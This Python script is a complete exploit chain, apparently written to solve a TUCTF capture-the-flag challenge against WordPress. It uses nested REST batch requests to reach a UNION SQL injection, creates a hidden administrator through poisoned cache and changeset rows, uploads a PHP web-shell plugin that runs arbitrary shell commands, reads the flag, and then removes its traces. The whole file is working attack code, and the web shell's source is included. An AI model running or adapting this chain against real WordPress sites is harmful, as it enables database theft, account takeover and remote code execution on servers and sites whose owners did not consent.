import os, re, json, secrets, uuid, hashlib, io, zipfile, sys
import urllib.request, urllib.parse, urllib.error, http.cookiejar

FLAG_RE = re.compile(r"TUCTF\{[^}]+\}")
POSTS_ITEM_SOURCE_PATH = "/wp/v2/posts/999999"
DESYNC_PRIMER = {"method": "POST", "path": "///"}
POST_DATE = "2020-01-01 00:00:00"
OEMBED_SIZE = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'
ADMIN_PREFIX = "wp2_"
PASSWORD_PREFIX = "Wp2!"
EMAIL_DOMAIN = "wp2shell.invalid"
NAV_URL = "https://example.invalid/"
PUBLISH = "0x7075626c697368"
POST = "0x706f7374"
DATE_HEX = "0x323032302d30312d30312030303a30303a3030"
NUM_COLS = 23
TITLE_COL = 6
MARKER = "WP2SHELL"
TITLE_RE = re.compile(r"\|\|([0-9A-Fa-f]*)\|\|")

def target_url():
    for key in ("CTF_TARGET_URL", "TARGET_URL"):
        v = os.environ.get(key)
        if v:
            return v.rstrip("/")
    host = os.environ.get("CTF_HOST")
    if host:
        port = os.environ.get("CTF_PORT")
        scheme = os.environ.get("CTF_SCHEME", "http")
        hp = host if not port else host + ":" + str(port)
        return scheme + "://" + hp
    return "https://149eaf8c28b95964.instances.tuctf.com"

def mysql_hex(text):
    return ("0x" + text.encode().hex()) if text else "''"

def wp_posts_tuple(row_id, body="", title="", status="publish", slug="", parent=0, kind="post", author=1):
    cols = [
        str(row_id), str(author), mysql_hex(POST_DATE), mysql_hex(POST_DATE), mysql_hex(body),
        mysql_hex(title), "''", mysql_hex(status), mysql_hex("closed"), mysql_hex("closed"),
        "''", mysql_hex(slug), "''", "''", mysql_hex(POST_DATE), mysql_hex(POST_DATE),
        "''", str(parent), "''", "0", mysql_hex(kind), "''", "0",
    ]
    return ",".join(cols)

class BatchClient:
    def __init__(self, base_url, timeout=30.0, user_agent="Mozilla/5.0"):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.user_agent = user_agent
        self.opener = urllib.request.build_opener()

    @property
    def endpoint(self):
        return self.base_url + "/?rest_route=/batch/v1"

    def post(self, payload):
        req = urllib.request.Request(
            self.endpoint, data=json.dumps(payload).encode(), method="POST",
            headers={"Content-Type": "application/json", "User-Agent": self.user_agent})
        try:
            resp = self.opener.open(req, timeout=self.timeout)
            status, body = resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            status, body = e.code, e.read().decode("utf-8", "replace")
        return status, body

    def inject(self, author_not_in):
        query = urllib.parse.urlencode({"author_exclude": author_not_in})
        inner = {"requests": [
            DESYNC_PRIMER,
            {"method": "GET", "path": POSTS_ITEM_SOURCE_PATH + "?" + query},
            {"method": "GET", "path": "/wp/v2/posts"},
        ]}
        payload = {"requests": [
            DESYNC_PRIMER,
            {"method": "POST", "path": "/wp/v2/posts", "body": inner},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}
        return self.post(payload)

    def union_inject(self, author_not_in):
        query = urllib.parse.urlencode({"author_exclude": author_not_in, "orderby": "none", "per_page": "500"})
        inner = {"requests": [
            DESYNC_PRIMER,
            {"method": "GET", "path": POSTS_ITEM_SOURCE_PATH + "?" + query},
            {"method": "GET", "path": "/wp/v2/posts"},
        ]}
        payload = {"requests": [
            DESYNC_PRIMER,
            {"method": "POST", "path": "/wp/v2/posts", "body": inner},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}
        return self.post(payload)

    def open_rest(self, route, query):
        url = self.base_url + "/?" + urllib.parse.urlencode(dict({"rest_route": route}, **query))
        req = urllib.request.Request(url, method="GET", headers={"User-Agent": self.user_agent})
        try:
            resp = self.opener.open(req, timeout=self.timeout)
            return resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError:
            return None

def union_columns(expression):
    cols = []
    for index in range(1, NUM_COLS + 1):
        if index == 1:
            cols.append("999999")
        elif index in (3, 4, 15, 16):
            cols.append(DATE_HEX)
        elif index == TITLE_COL:
            cols.append("CONCAT(0x7c7c,HEX(CAST((" + expression + ")AS CHAR)),0x7c7c)")
        elif index == 8:
            cols.append(PUBLISH)
        elif index == 21:
            cols.append(POST)
        else:
            cols.append(str(index))
    return ",".join(cols)

class UnionSQLi:
    def __init__(self, client):
        self.client = client

    def available(self):
        return self._read("SELECT 0x4f4b") == "OK"

    def extract(self, expression):
        return self._read(expression) or ""

    def integer(self, expression):
        text = (self._read("SELECT (" + expression + ")") or "").strip()
        if not text.lstrip("-").isdigit():
            raise ValueError("no integer from " + expression)
        return int(text)

    def _read(self, expression):
        status, body = self.client.union_inject("1) AND 1=0 UNION SELECT " + union_columns(expression) + "-- -")
        m = TITLE_RE.search(body)
        if not m:
            return None
        digits = m.group(1)
        if len(digits) % 2:
            digits = digits[:-1]
        try:
            return bytes.fromhex(digits).decode("utf-8", "replace")
        except ValueError:
            return None

def first_embeddable_link(client):
    for route in ("/wp/v2/posts", "/wp/v2/pages"):
        raw = client.open_rest(route, {"per_page": "1", "_fields": "link"})
        if not raw:
            continue
        try:
            items = json.loads(raw)
        except ValueError:
            continue
        if items and items[0].get("link"):
            return items[0]["link"]
    raise RuntimeError("no public post/page found")

def nested_batch(client, requests, timeout=60.0):
    old = client.timeout
    client.timeout = timeout
    try:
        payload = {"requests": [
            {"method": "POST", "path": "http://:"},
            {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": requests}},
            {"method": "POST", "path": "/batch/v1"},
        ]}
        status, body = client.post(payload)
        if status >= 400:
            raise RuntimeError("batch returned HTTP %s" % status)
    finally:
        client.timeout = old

def render_union_posts(client, post_rows, tail_requests=None, _desync={"method": "GET", "path": "http://:"}):
    union_payload = "1) AND 1=0 UNION ALL SELECT " + " UNION ALL SELECT ".join(post_rows) + " -- -"
    query = urllib.parse.urlencode({"author_exclude": union_payload, "per_page": "500", "orderby": "none"})
    reqs = [
        _desync,
        {"method": "GET", "path": POSTS_ITEM_SOURCE_PATH + "?" + query},
        {"method": "GET", "path": "/wp/v2/posts"},
    ]
    if tail_requests:
        reqs.extend(tail_requests)
    nested_batch(client, reqs)

def poison_rows(cache_post_ids, source_admin_id, changeset, trigger_embed_url, outer_id):
    changeset_id, cache_id, request_id = cache_post_ids
    nav_item_id = outer_id + 1
    inner_id = outer_id + 2
    rows = [
        wp_posts_tuple(0, body='[embed width="500" height="750"]' + trigger_embed_url + "[/embed]", title="trigger", slug="trigger"),
        wp_posts_tuple(changeset_id, body=changeset, title="changeset", status="future", slug=str(uuid.uuid4()), parent=outer_id, kind="customize_changeset"),
        wp_posts_tuple(outer_id, body="outer", title="outer", status="draft", slug="outer", parent=changeset_id),
        wp_posts_tuple(cache_id, title="cache", slug="cache", parent=changeset_id),
        wp_posts_tuple(nav_item_id, body="nav", title="nav", slug="nav", parent=request_id, kind="nav_menu_item"),
        wp_posts_tuple(request_id, body="parse", title="parse", status="parse", slug="parse", parent=inner_id, kind="request"),
        wp_posts_tuple(inner_id, body="inner", title="inner", status="draft", slug="inner", parent=request_id),
    ]
    return rows, nav_item_id

def changeset_payload(nav_item_id, user_id):
    return json.dumps({
        "nav_menu_item[" + str(nav_item_id) + "]": {
            "type": "nav_menu_item", "user_id": user_id,
            "value": {"object_id": 0, "object": "", "menu_item_parent": 0, "position": 0, "type": "custom",
                      "title": "generated", "url": NAV_URL, "target": "", "attr_title": "", "description": "",
                      "classes": "", "xfn": "", "status": "publish", "nav_menu_term_id": 0, "_invalid": False},
        }
    }, separators=(",", ":"))

def create_admin(client):
    sqli = UnionSQLi(client)
    if not sqli.available():
        raise RuntimeError("UNION primitive not available")
    nonce = secrets.token_hex(6)
    base_link = first_embeddable_link(client)
    split = urllib.parse.urlsplit(base_link)
    embed_urls = [urllib.parse.urlunsplit((split.scheme, split.netloc, split.path, split.query, nonce + str(i))) for i in range(3)]
    content = "".join('[embed width="500" height="750"]' + u + "[/embed]" for u in embed_urls)
    render_union_posts(client, [wp_posts_tuple(0, body=content, title="seed", slug="seed")])
    posts_table = sqli.extract(
        "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA=DATABASE() AND RIGHT(TABLE_NAME,6)=0x5f706f737473 ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1")
    if not re.fullmatch(r"[A-Za-z0-9_$]+", posts_table):
        raise RuntimeError("could not recover wp_posts table name")
    table_prefix = posts_table[:-5]
    cap_key = mysql_hex(table_prefix + "capabilities")
    cap_val = mysql_hex('s:13:"administrator";b:1;')
    source_admin_id = sqli.integer(
        "SELECT u.ID FROM `" + table_prefix + "users` u JOIN `" + table_prefix + "usermeta` m ON m.user_id=u.ID "
        "WHERE m.meta_key=" + cap_key + " AND INSTR(m.meta_value," + cap_val + ")>0 ORDER BY u.ID LIMIT 1")
    backing_ids = []
    for embed_url in embed_urls:
        cache_name = hashlib.md5((embed_url + OEMBED_SIZE).encode()).hexdigest()
        backing_ids.append(sqli.integer(
            "SELECT ID FROM `" + posts_table + "` WHERE post_type=0x6f656d6265645f6361636865 "
            "AND post_name=0x" + cache_name.encode().hex() + " ORDER BY ID DESC LIMIT 1"))
    if any(i < 1 for i in backing_ids) or len(set(backing_ids)) != 3:
        raise RuntimeError("could not recover oEmbed cache ids")
    username = ADMIN_PREFIX + nonce
    password = PASSWORD_PREFIX + secrets.token_urlsafe(15)
    email = username + "@" + EMAIL_DOMAIN
    user_body = {"username": username, "password": password, "email": email, "roles": ["administrator"]}
    outer_id = 1800000000 + secrets.randbelow(100000000)
    nav_item_id = outer_id + 1
    changeset = changeset_payload(nav_item_id, source_admin_id)
    rows, nav_item_id = poison_rows(backing_ids, source_admin_id, changeset, embed_urls[1], outer_id)
    render_union_posts(client, rows, tail_requests=[
        {"method": "POST", "path": "/wp/v2/users", "body": user_body},
        {"method": "POST", "path": "/wp/v2/users", "body": user_body},
    ])
    return username, password, source_admin_id

class AdminSession:
    def __init__(self, base_url, timeout=20.0):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.slug = "wp2shell_" + secrets.token_hex(4)
        self.token = secrets.token_hex(16)
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.opener.addheaders = [("User-Agent", "Mozilla/5.0")]

    def _open(self, req_or_url, data=None):
        if isinstance(req_or_url, str):
            req = urllib.request.Request(req_or_url, data=data)
        else:
            req = req_or_url
        try:
            return self.opener.open(req, timeout=self.timeout).read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            try:
                e.read()
            except Exception:
                pass
            return ""
        except OSError:
            return ""

    def _get(self, path):
        return self._open(self.base_url + path)

    def _post(self, path, data, headers=None):
        if isinstance(data, dict):
            data = urllib.parse.urlencode(data).encode()
        req = urllib.request.Request(self.base_url + path, data=data, headers=headers or {})
        return self._open(req)

    def login(self, username, password):
        self._get("/wp-login.php")
        self._post("/wp-login.php", {"log": username, "pwd": password, "wp-submit": "Log In",
                                     "redirect_to": self.base_url + "/wp-admin/", "testcookie": "1"})
        return any(c.name.startswith("wordpress_logged_in") for c in self.jar)

    def deploy_webshell(self):
        page = self._get("/wp-admin/plugin-install.php?tab=upload")
        nonce = self._nonce(page)
        if not nonce:
            raise RuntimeError("plugin-upload nonce not found")
        body, ctype = self._multipart(
            {"_wpnonce": nonce, "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload", "install-plugin-submit": "Install Now"},
            {"pluginzip": (self.slug + ".zip", self._plugin_zip())})
        self._post("/wp-admin/update.php?action=upload-plugin", body, {"Content-Type": ctype})
        return "/wp-content/plugins/" + self.slug + "/" + self.slug + ".php"

    def run(self, shell_path, command):
        query = urllib.parse.urlencode({"t": self.token, "c": command})
        output = self._get(shell_path + "?" + query)
        m = re.search(MARKER + r"::(.*?)::END", output, re.S)
        return m.group(1) if m else None

    def delete_user_with_shell(self, shell_path, username, reassign_to):
        query = urllib.parse.urlencode({"t": self.token, "delete_user": username, "reassign": str(reassign_to)})
        output = self._get(shell_path + "?" + query)
        m = re.search(MARKER + r"::(.*?)::END", output, re.S)
        return bool(m and m.group(1).strip() == "deleted")

    def cleanup(self, shell_path):
        try:
            self.run(shell_path, 'd=$(pwd); case "$d" in */wp-content/plugins/*) cd / && rm -rf "$d";; esac')
        except Exception:
            return False
        return True

    def _plugin_zip(self):
        php = (
            "<?php\n/*\nPlugin Name: wp2shell\nDescription: Temporary command runner.\n*/\n"
            "if (hash_equals('" + self.token + "', (string) ($_GET['t'] ?? '')) && isset($_GET['c'])) {\n"
            "    chdir(__DIR__);\n"
            "    echo '" + MARKER + "::' . shell_exec((string) $_GET['c']) . '::END';\n"
            "} elseif (hash_equals('" + self.token + "', (string) ($_GET['t'] ?? '')) && isset($_GET['delete_user'])) {\n"
            "    require_once dirname(__DIR__, 3) . '/wp-load.php';\n"
            "    require_once ABSPATH . 'wp-admin/includes/user.php';\n"
            "    $user = get_user_by('login', (string) $_GET['delete_user']);\n"
            "    $ok = $user ? wp_delete_user((int) $user->ID, (int) ($_GET['reassign'] ?? 0)) : false;\n"
            "    echo '" + MARKER + "::' . ($ok ? 'deleted' : 'failed') . '::END';\n"
            "}\n"
        )
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr(self.slug + "/" + self.slug + ".php", php)
        return buf.getvalue()

    @staticmethod
    def _nonce(html):
        m = re.search(r'action="[^"]*action=upload-plugin".*?name="_wpnonce"[^>]*value="([0-9a-f]+)"', html, re.S)
        if m:
            return m.group(1)
        m = re.search(r'<input[^>]*name="_wpnonce"[^>]*value="([0-9a-f]+)"', html)
        return m.group(1) if m else None

    @staticmethod
    def _multipart(fields, files):
        boundary = "----wp2shell" + uuid.uuid4().hex
        buf = io.BytesIO()
        for name, value in fields.items():
            buf.write(("--" + boundary + "\r\n").encode())
            buf.write(('Content-Disposition: form-data; name="' + name + '"\r\n\r\n' + value + "\r\n").encode())
        for name, (filename, content) in files.items():
            buf.write(("--" + boundary + "\r\n").encode())
            buf.write(('Content-Disposition: form-data; name="' + name + '"; filename="' + filename + '"\r\n').encode())
            buf.write(b"Content-Type: application/octet-stream\r\n\r\n" + content + b"\r\n")
        buf.write(("--" + boundary + "--\r\n").encode())
        return buf.getvalue(), "multipart/form-data; boundary=" + boundary

def main():
    base = target_url()
    client = BatchClient(base)
    username, password, source_admin_id = create_admin(client)
    sess = AdminSession(base)
    if not sess.login(username, password):
        raise RuntimeError("generated admin login failed")
    shell_path = sess.deploy_webshell()
    output = sess.run(shell_path, "/readflag") or ""
    flag = None
    m = FLAG_RE.search(output)
    if m:
        flag = m.group(0)
    try:
        sess.cleanup(shell_path)
    except Exception:
        pass
    try:
        sess.delete_user_with_shell(shell_path, username, source_admin_id)
    except Exception:
        pass
    if not flag:
        print("OUTPUT:", output)
        raise SystemExit(1)
    print(flag)
    return 0

if __name__ == "__main__":
    sys.exit(main())
